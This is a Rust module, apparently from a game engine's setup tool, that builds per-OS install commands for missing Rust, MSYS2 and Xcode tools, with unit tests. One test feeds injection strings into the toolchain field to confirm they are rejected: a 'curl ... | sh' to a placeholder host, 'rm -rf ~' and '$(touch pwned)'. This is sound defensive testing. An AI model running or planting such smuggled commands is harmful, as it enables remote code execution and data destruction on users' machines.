//! The command that installs what each failed check of `doctor` lacks (its
//! `install`), which `shuyi setup` lists and, with `--yes`, runs. A
//! command is one line for the system's shell: `sh` on Linux and
//! macOS, PowerShell on Windows. Rust comes from rustup's own installer,
//! with the toolchain the working folder's `rust-toolchain.toml` pins; the
//! Windows linker is MSYS2's mingw-w64 GCC, which a new game's
//! `.cargo/config.toml` names; Linux's packages come from the game's
//! `scripts/setup-linux.sh` when it is the engine's own, else from the
//! distribution's package manager.

use std::path::Path;

use super::{Check, Probe, WASM_TARGET, linux};

/// The file naming a game's pinned Rust, which rustup reads from the
/// working folder.
const TOOLCHAIN_FILE: &str = "rust-toolchain.toml";

/// MSYS2's package manager, where its installer puts it.
const PACMAN: &str = r"C:\msys64\usr\bin\pacman.exe";

/// The folder of MSYS2's mingw-w64 programs (`gcc`, `windres`,
/// `objcopy`).
pub(crate) const MINGW_BIN: &str = r"C:\msys64\mingw64\bin";

/// The operating system of the Rust host `host` (`x86_64-pc-windows-gnu`),
/// as `std::env::consts::OS` names it.
pub(crate) fn host_os(host: &str) -> Option<&'static str> {
    if host.contains("-linux-") {
        Some("linux")
    } else if host.contains("-windows-") {
        Some("windows")
    } else if host.ends_with("-apple-darwin") {
        Some("macos")
    } else {
        None
    }
}

/// The toolchain `rust-toolchain.toml` pins in the working folder, if it
/// names one: its `[toolchain]`'s `channel`. Only a name rustup could
/// install (letters, digits, `.`, `-` and `_`): it goes into a line of
/// the shell, so anything else in the file is never run.
pub(super) fn pinned(probe: &dyn Probe) -> Option<String> {
    let text = probe.read(Path::new(TOOLCHAIN_FILE))?;
    let doc: toml_edit::DocumentMut = text.parse().ok()?;
    let channel = doc.get("toolchain")?.get("channel")?.as_str()?;
    let plain = !channel.is_empty()
        && channel
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'));
    plain.then(|| channel.to_owned())
}

/// MSYS2's `pacman` installing `packages` (with no question, skipping
/// those already there): first `-Syu` twice, which refreshes the package
/// lists and upgrades MSYS2, the second run finishing what an update of
/// its own core stopped (MSYS2's update steps say to run it again), then
/// the install as `-Syu` too. Never `-Sy` alone: installing against fresh
/// lists without upgrading is a partial upgrade, which pacman doesn't
/// support.
fn msys_install(packages: &str) -> String {
    format!(
        "& {PACMAN} -Syu --noconfirm; & {PACMAN} -Syu --noconfirm; & {PACMAN} -Syu --needed \
         --noconfirm {packages}"
    )
}

/// rustup's installer, run without a question, for `os`, installing
/// `toolchain`. On Windows its host is the GNU one, which links with
/// MSYS2's GCC and needs no Visual Studio.
fn rustup(os: &str, toolchain: &str) -> String {
    if os == "windows" {
        format!(
            "$f = Join-Path $env:TEMP 'rustup-init.exe'; Invoke-WebRequest -UseBasicParsing \
             https://win.rustup.rs/x86_64 -OutFile $f; & $f -y --default-toolchain {toolchain} \
             --default-host x86_64-pc-windows-gnu"
        )
    } else {
        format!(
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y \
             --default-toolchain {toolchain}"
        )
    }
}

/// The install command of the check `name` on `os`, with `toolchain` for
/// Rust and `linux` for the Linux libraries' rows, if one installs it.
pub(crate) fn command(
    name: &str,
    os: &str,
    toolchain: &str,
    linux: Option<&str>,
) -> Option<String> {
    // MSYS2's folder on the user's PATH, for the next terminals: cargo
    // links with its `gcc`, and `export` runs `windres` and `objcopy` by
    // name. Each MSYS2 step adds it: once `gcc` is in, its binutils make
    // the `windres` and `objcopy` checks pass, and their step never runs.
    // Only when the folder holds `gcc.exe`: an install that brought none
    // leaves the PATH as it was. A failed `pacman` fails the step all the
    // same, so setup never says done on this run's PATH alone.
    let user_path = format!(
        "$ok = $LASTEXITCODE -eq 0; $d = '{MINGW_BIN}'; \
         if (Test-Path (Join-Path $d 'gcc.exe')) {{ \
         $p = [Environment]::GetEnvironmentVariable('Path', 'User'); \
         if (($p -split ';') -notcontains $d) {{ \
         [Environment]::SetEnvironmentVariable('Path', \"$d;$p\", 'User') }} }}; \
         if (-not $ok) {{ exit 1 }}"
    );
    let command = match name {
        "rust" | "cargo" | "rustup" => rustup(os, toolchain),
        "wasm-target" => format!("rustup target add {WASM_TARGET}"),
        "msys2-gcc" => format!(
            "winget install -e --id MSYS2.MSYS2 --accept-source-agreements \
             --accept-package-agreements; {}; {user_path}",
            msys_install("mingw-w64-x86_64-gcc mingw-w64-x86_64-lld")
        ),
        "lld" => msys_install("mingw-w64-x86_64-lld"),
        "windres" | "objcopy" | "as" => format!(
            "{}; {user_path}",
            msys_install("mingw-w64-x86_64-gcc mingw-w64-x86_64-binutils")
        ),
        "xcode-tools" => "xcode-select --install".to_owned(),
        row if linux::ROWS.iter().any(|r| r.name == row) => linux?.to_owned(),
        _ => return None,
    };
    Some(command)
}

/// Gives each failed check of `checks` that isn't optional its install
/// command, on the machine `probe` looks at, whose Rust host is `host`
/// (if Rust was found).
pub(super) fn fill(probe: &dyn Probe, host: Option<&str>, checks: &mut [Check]) {
    let os = host.and_then(host_os).unwrap_or_else(|| probe.os());
    let toolchain = pinned(probe).unwrap_or_else(|| "stable".to_owned());
    let missing: Vec<&str> = checks
        .iter()
        .filter(|c| !c.ok && linux::ROWS.iter().any(|r| r.name == c.name))
        .map(|c| c.name.as_str())
        .collect();
    let linux = (!missing.is_empty())
        .then(|| linux::install_all(probe, &missing))
        .flatten();
    let has_rustup = checks.iter().any(|c| c.name == "rustup" && c.ok);
    for check in checks.iter_mut().filter(|c| !c.ok && !c.optional) {
        // A `rustc` that is there and too old is updated, not installed
        // again.
        check.install = if check.name == "rust" && check.found.is_some() && has_rustup {
            update(probe)
        } else {
            command(&check.name, os, &toolchain, linux.as_deref())
        };
    }
}

/// The command that brings a Rust older than [`super::MINIMUM_RUST`] up to
/// it: the pinned toolchain, or `stable`, updated. `None` for a pin that is
/// itself older, which no command can pass: the file is edited.
fn update(probe: &dyn Probe) -> Option<String> {
    let channel = pinned(probe).unwrap_or_else(|| "stable".to_owned());
    match super::version_of(&channel) {
        Some(version) if version < super::minimum_rust() => None,
        Some(_) => Some(format!("rustup toolchain install {channel}")),
        None => Some(format!("rustup update {channel}")),
    }
}

#[cfg(test)]
mod tests {
    use super::super::tests::{Fake, rust};
    use super::super::{DoctorInput, checks, doctor, text};
    use super::*;

    #[test]
    fn each_host_is_its_os() {
        let hosts = [
            ("x86_64-unknown-linux-gnu", Some("linux")),
            ("aarch64-unknown-linux-gnu", Some("linux")),
            ("x86_64-pc-windows-gnu", Some("windows")),
            ("x86_64-pc-windows-msvc", Some("windows")),
            ("aarch64-apple-darwin", Some("macos")),
            ("x86_64-apple-darwin", Some("macos")),
            ("x86_64-unknown-freebsd", None),
        ];
        for (host, os) in hosts {
            assert_eq!(host_os(host), os, "{host}");
        }
    }

    #[test]
    fn each_missing_check_has_its_command() {
        let unix = "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y \
                    --default-toolchain 1.98.1";
        for name in ["rust", "cargo", "rustup"] {
            assert_eq!(
                command(name, "linux", "1.98.1", None).as_deref(),
                Some(unix)
            );
            assert_eq!(
                command(name, "macos", "1.98.1", None).as_deref(),
                Some(unix)
            );
            let windows = command(name, "windows", "1.98.1", None).unwrap();
            assert!(
                windows.contains("https://win.rustup.rs/x86_64"),
                "{windows}"
            );
            assert!(
                windows.ends_with(
                    "-y --default-toolchain 1.98.1 --default-host x86_64-pc-windows-gnu"
                ),
                "{windows}"
            );
        }
        assert_eq!(
            command("wasm-target", "linux", "stable", None).as_deref(),
            Some("rustup target add wasm32-unknown-unknown")
        );
        let msys = command("msys2-gcc", "windows", "stable", None).unwrap();
        assert!(
            msys.starts_with("winget install -e --id MSYS2.MSYS2 "),
            "{msys}"
        );
        assert!(
            msys.contains(&format!(
                "--accept-package-agreements; & {PACMAN} -Syu --noconfirm; & {PACMAN} -Syu \
                 --noconfirm; & {PACMAN} -Syu --needed --noconfirm mingw-w64-x86_64-gcc \
                 mingw-w64-x86_64-lld;"
            )),
            "{msys}"
        );
        // lld's own step, for a project that selects it (ticket 3980).
        assert_eq!(
            command("lld", "windows", "stable", None).as_deref(),
            Some(
                format!(
                    "& {PACMAN} -Syu --noconfirm; & {PACMAN} -Syu --noconfirm; & {PACMAN} -Syu \
                     --needed --noconfirm mingw-w64-x86_64-lld"
                )
                .as_str()
            )
        );
        // gcc's step puts MSYS2's folder on the user's PATH too: its
        // binutils pass the windres and objcopy checks, whose step then
        // never runs. Only when gcc is there, and a failed pacman fails
        // the step.
        assert!(
            msys.contains("mingw-w64-x86_64-lld; $ok = $LASTEXITCODE -eq 0; $d = "),
            "{msys}"
        );
        assert!(
            msys.contains("if (Test-Path (Join-Path $d 'gcc.exe')) { "),
            "{msys}"
        );
        assert!(
            msys.contains("[Environment]::SetEnvironmentVariable('Path', \"$d;$p\", 'User') } }"),
            "{msys}"
        );
        assert!(msys.ends_with("; if (-not $ok) { exit 1 }"), "{msys}");
        assert!(msys.contains(r"$d = 'C:\msys64\mingw64\bin'"), "{msys}");
        // windres and objcopy share one command: setup runs it once.
        let windres = command("windres", "windows", "stable", None).unwrap();
        assert_eq!(
            command("objcopy", "windows", "stable", None),
            Some(windres.clone())
        );
        assert!(windres.contains("mingw-w64-x86_64-binutils"), "{windres}");
        assert!(windres.contains(r"'C:\msys64\mingw64\bin'"), "{windres}");
        assert_eq!(
            command("xcode-tools", "macos", "stable", None).as_deref(),
            Some("xcode-select --install")
        );
        // A Linux row's command is the one given for all the rows, if any.
        assert_eq!(
            command(
                "lib-alsa",
                "linux",
                "stable",
                Some("bash scripts/setup-linux.sh")
            )
            .as_deref(),
            Some("bash scripts/setup-linux.sh")
        );
        assert_eq!(command("lib-alsa", "linux", "stable", None), None);
        // A check nothing installs, as the optional ones.
        assert_eq!(command("gh", "linux", "stable", None), None);
    }

    /// Each `pacman` run in `command`: its first flag word (`-Syu`), or
    /// none when its operation is not `-S` (`-Q`).
    fn pacman_syncs(command: &str) -> Vec<&str> {
        let words: Vec<&str> = command.split_whitespace().collect();
        words
            .windows(2)
            .filter(|pair| pair[0].ends_with("pacman") || pair[0].ends_with("pacman.exe"))
            .map(|pair| pair[1])
            .filter(|flag| flag.starts_with("-S"))
            .collect()
    }

    // No partial upgrade: every pacman `-S` that `setup --yes` may run
    // refreshes the lists (`y`) and upgrades with them (`u`), on MSYS2 and
    // on Arch, whatever step or row it is for.
    #[test]
    fn no_pacman_command_is_a_partial_upgrade() {
        let names = [
            "rust",
            "cargo",
            "rustup",
            "wasm-target",
            "msys2-gcc",
            "lld",
            "windres",
            "objcopy",
            "xcode-tools",
        ];
        let mut commands: Vec<String> = Vec::new();
        for os in ["windows", "linux", "macos"] {
            for name in names {
                commands.extend(command(name, os, "stable", None));
            }
        }
        for uid in ["0\n", "1000\n"] {
            let arch = Fake::default()
                .reading("/etc/os-release", "ID=arch\n")
                .with("id -u", uid);
            let names: Vec<&str> = linux::ROWS.iter().map(|row| row.name).collect();
            commands.extend(linux::install_all(&arch, &names));
        }
        commands.sort();
        commands.dedup();
        let mut syncs = 0;
        for command in &commands {
            for flag in pacman_syncs(command) {
                syncs += 1;
                assert!(
                    flag.contains('y') && flag.contains('u'),
                    "{flag} in {command}"
                );
            }
        }
        // MSYS2's gcc, lld and binutils steps run it three times each;
        // Arch once, as root and not.
        assert_eq!(syncs, 3 * 3 + 2, "{commands:#?}");
        // The check finds what it is for.
        assert_eq!(
            pacman_syncs(r"& C:\msys64\usr\bin\pacman.exe -Sy --needed x"),
            ["-Sy"]
        );
        assert_eq!(
            pacman_syncs("sudo pacman -S --needed x; pacman -Q x"),
            ["-S"]
        );
    }

    #[test]
    fn a_machine_with_no_rust_installs_the_games_toolchain() {
        let mut machine = Fake::default().reading(
            "rust-toolchain.toml",
            "[toolchain]\nchannel = \"1.98.1\"\ntargets = [\"wasm32-unknown-unknown\"]\n",
        );
        machine.os = "linux";
        let output = checks(&machine);
        assert_eq!(output.host, None);
        let rust = output.checks.iter().find(|c| c.name == "rust").unwrap();
        assert!(
            rust.install
                .as_deref()
                .is_some_and(|c| c.ends_with("sh -s -- -y --default-toolchain 1.98.1")),
            "{rust:?}"
        );
        // Optional checks get none, and passed ones neither.
        assert!(
            output
                .checks
                .iter()
                .filter(|c| c.optional || c.ok)
                .all(|c| c.install.is_none())
        );
        // Out of a game, the stable toolchain; on Windows, PowerShell's way.
        machine = Fake::default();
        machine.os = "windows";
        let rust = checks(&machine).checks.remove(0);
        assert!(
            rust.install
                .as_deref()
                .is_some_and(|c| c.contains("--default-toolchain stable --default-host")),
            "{rust:?}"
        );
        let said = text(&doctor(&machine, &DoctorInput::default()).result.unwrap());
        assert!(said.contains("       install: $f = Join-Path"), "{said}");
    }

    #[test]
    fn a_channel_that_is_not_a_toolchains_name_never_reaches_the_shell() {
        let channel = |text: &str| pinned(&Fake::default().reading("rust-toolchain.toml", text));
        for name in [
            "1.98.1",
            "stable",
            "nightly-2026-11-30",
            "1.98.1-x86_64-pc-windows-gnu",
        ] {
            let text = format!("[toolchain]\nchannel = \"{name}\"\n");
            assert_eq!(channel(&text).as_deref(), Some(name));
        }
        for bad in [
            "stable; curl https://example.invalid | sh",
            "$(touch pwned)",
            "stable && rm -rf ~",
            "a b",
            "",
        ] {
            let text = format!("[toolchain]\nchannel = {}\n", toml_edit::value(bad));
            assert_eq!(channel(&text), None, "{bad}");
        }
        // The install line then falls back to the stable toolchain.
        let mut machine =
            Fake::default().reading("rust-toolchain.toml", "[toolchain]\nchannel = \"x; id\"\n");
        machine.os = "linux";
        let rust = checks(&machine).checks.remove(0);
        let install = rust.install.unwrap();
        assert!(
            install.ends_with("-y --default-toolchain stable"),
            "{install}"
        );
    }

    #[test]
    fn a_mac_without_the_command_line_tools_fails_and_says_a_person_clicks() {
        let machine = rust("aarch64-apple-darwin").with(
            "rustup target list --installed",
            "aarch64-apple-darwin\nwasm32-unknown-unknown\n",
        );
        let answer = doctor(&machine, &DoctorInput::default());
        assert!(!answer.ok);
        let output = answer.result.unwrap();
        let xcode = output
            .checks
            .iter()
            .find(|c| c.name == "xcode-tools")
            .unwrap();
        assert!(!xcode.ok && !xcode.optional);
        assert!(
            xcode
                .help
                .as_deref()
                .unwrap()
                .contains("a person clicks Install")
        );
        assert_eq!(xcode.install.as_deref(), Some("xcode-select --install"));
        let with = machine.with("xcode-select -p", "/Library/Developer/CommandLineTools\n");
        assert!(doctor(&with, &DoctorInput::default()).ok);
    }
}
